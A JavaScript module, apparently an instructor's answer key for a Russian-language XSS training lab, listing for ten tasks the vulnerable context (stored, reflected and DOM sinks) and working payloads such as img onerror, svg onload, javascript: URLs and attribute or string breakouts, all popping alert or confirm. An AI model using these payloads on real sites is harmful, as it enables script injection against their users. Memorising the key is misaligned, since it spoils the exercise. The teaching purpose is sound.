/**
 * Payloads для DOCS/practice1-qa.txt (преподаватель).
 * Контекст: practice/1, задания 1–10.
 */
module.exports = {
  1: {
    context: "Stored · HTML-тело · POST поле bio → .practice-card__bio",
    payloads: [
      "<img src=x onerror=alert('p1-1')>",
      "<script>alert(1)</script>",
      "<svg/onload=alert(1)>",
      "<body onload=alert(1)>",
      "<iframe src=javascript:alert(1)>",
      "<details open ontoggle=alert(1)>",
    ],
    note: "Отправить форму → F5 → alert у всех посетителей. <script> здесь может сработать (не innerHTML).",
  },
  2: {
    context: "Reflected · ?tag= → текст в <strong> (.tag-line)",
    payloads: [
      "/practice/1/2?tag=<img src=x onerror=alert('p1-2')>",
      "/practice/1/2?tag=<svg/onload=alert(1)>",
      "/practice/1/2?tag=<marquee onstart=alert(1)>",
      "/practice/1/2?tag=<input onfocus=alert(1) autofocus>",
      "/practice/1/2?tag=<img src=x onerror=confirm(1)>",
    ],
    note: "Открыть URL — alert сразу. Без ?tag= payload пропадает.",
  },
  3: {
    context: "Stored · поле «Имя» → title=\"…\" (телефон безопасен)",
    payloads: [
      "\"><img src=x onerror=alert('p1-3')>",
      "\" onmouseover=\"alert('p1-3')\" x=\"",
      "\" onfocus=alert(1) autofocus x=\"",
      "\" onclick=alert(1) x=\"",
      "\"><svg/onload=alert(1)>",
    ],
    note: "POST → F5. Часть payload срабатывает при наведении/фокусе на элемент.",
  },
  4: {
    context: "Reflected · ?link= → href у a.invite-link",
    payloads: [
      "/practice/1/4?link=javascript:alert('p1-4')",
      "/practice/1/4?link=JaVaScRiPt:alert(1)",
      "/practice/1/4?link=\"><img src=x onerror=alert('p1-4')>",
      "/practice/1/4?link=javascript:alert(document.domain)",
      "/practice/1/4?link=data:text/html,<script>alert(1)</script>",
    ],
    note: "javascript: и data: — нужен клик «Перейти». img/onerror — alert при загрузке.",
  },
  5: {
    context: "DOM · #city= → innerHTML в #p15-out (hash не уходит на сервер). Можно вставить payload в поле «Город» и нажать «Показать маршрут».",
    payloads: [
      "/practice/1/5#city=" + encodeURIComponent("<img src=x onerror=alert('p1-5')>"),
      "<img src=x onerror=alert('p1-5')>",
      "<svg/onload=alert('p1-5')>",
      "<details open ontoggle=alert('p1-5')>",
      "<input onfocus=alert('p1-5') autofocus>",
      "</strong><img src=x onerror=alert('p1-5')>",
    ],
    note: "Нужен hash #city=, не ?city=. После входа hash сохраняется. <script> через innerHTML не выполняется.",
  },
  6: {
    context: "Stored · поле «Текст» → .board-post__body (заголовок escapeHtml)",
    payloads: [
      "Текст: <img src=x onerror=alert('p1-6')>",
      "<svg/onload=alert(1)>",
      "<details open ontoggle=alert(1)>",
      "<video><source onerror=alert(1)>",
      "<marquee onstart=alert(1)>",
      "<iframe src=javascript:alert(1)>",
    ],
    note: "Payload в «Текст», не в заголовок. POST → F5.",
  },
  7: {
    context: "Reflected · ?promo= → value=\"…\" у input.coupon-field",
    payloads: [
      "/practice/1/7?promo=\" onfocus=alert('p1-7') autofocus=\"",
      "/practice/1/7?promo=\"><img src=x onerror=alert('p1-7')>",
      "/practice/1/7?promo=\" onmouseover=alert(1) x=\"",
      "/practice/1/7?promo=\" onclick=alert(1) x=\"",
      "/practice/1/7?promo=' autofocus onfocus=alert(1) x='",
    ],
    note: "Выход из value=\" через \". autofocus — alert без наведения.",
  },
  8: {
    context: "Stored · POST nick → onmouseover=\"pulse('…')\"",
    payloads: [
      "');alert('p1-8');//",
      "' onmouseover=alert('p1-8') x='",
      "';-alert(1)-'",
      "');confirm(1);//",
      "' onfocus=alert(1) autofocus x='",
    ],
    note: "POST → F5. Закрытие JS-строки pulse('…') или новый атрибут onmouseover.",
  },
  9: {
    context: "DOM · ?code= → document.write('<textarea>…'+code…) — закрыть textarea",
    payloads: [
      "/practice/1/9?code=</textarea><img src=x onerror=alert('p1-9')>",
      "/practice/1/9?code=</textarea><svg/onload=alert(1)>",
      "/practice/1/9?code=</textarea><script>alert('p1-9')</script>",
      "/practice/1/9?code=</textarea><img src=x onerror=confirm(1)>",
      "/practice/1/9?code=</textarea><body onload=alert(1)>",
    ],
    note: "Без </textarea> payload остаётся текстом внутри textarea. Ctrl+U: code не в HTML сервера.",
  },
  10: {
    context: "DOM · textarea → innerHTML #p110-preview (без сервера)",
    payloads: [
      "<img src=x onerror=alert('p1-10')>",
      "<svg/onload=alert(1)>",
      "<img src=x onerror=confirm(1)>",
      "<details open ontoggle=alert(1)>",
      "<marquee onstart=alert(1)>",
      "<input onfocus=alert(1) autofocus>",
    ],
    note: "Ввод в textarea — сразу в превью. F5 сбрасывает. <script> через innerHTML не выполняется.",
  },
};
